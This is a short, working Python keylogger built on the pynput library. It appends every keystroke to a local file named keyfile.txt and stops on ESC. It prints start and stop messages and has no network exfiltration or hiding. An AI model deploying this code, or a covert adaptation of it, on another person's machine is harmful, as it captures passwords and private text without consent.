from pynput import keyboard

def on_press(key):
    try:
        char = str(key.char)
        if char is not None:
            log_key(char)
    except AttributeError:
        key_name = str(key).split('.')[-1]
        log_key(f"[{key_name}]")

def log_key(text):
    with open("keyfile.txt", "a") as f:
        f.write(text)
        
def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogger stopped. Check keyfile.txt for the logged keys.")
        return False  # Stop listener
    
if __name__ == "__main__":
    print("Keylogger started. Press ESC to stop.")
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
            listener.join()
            

       
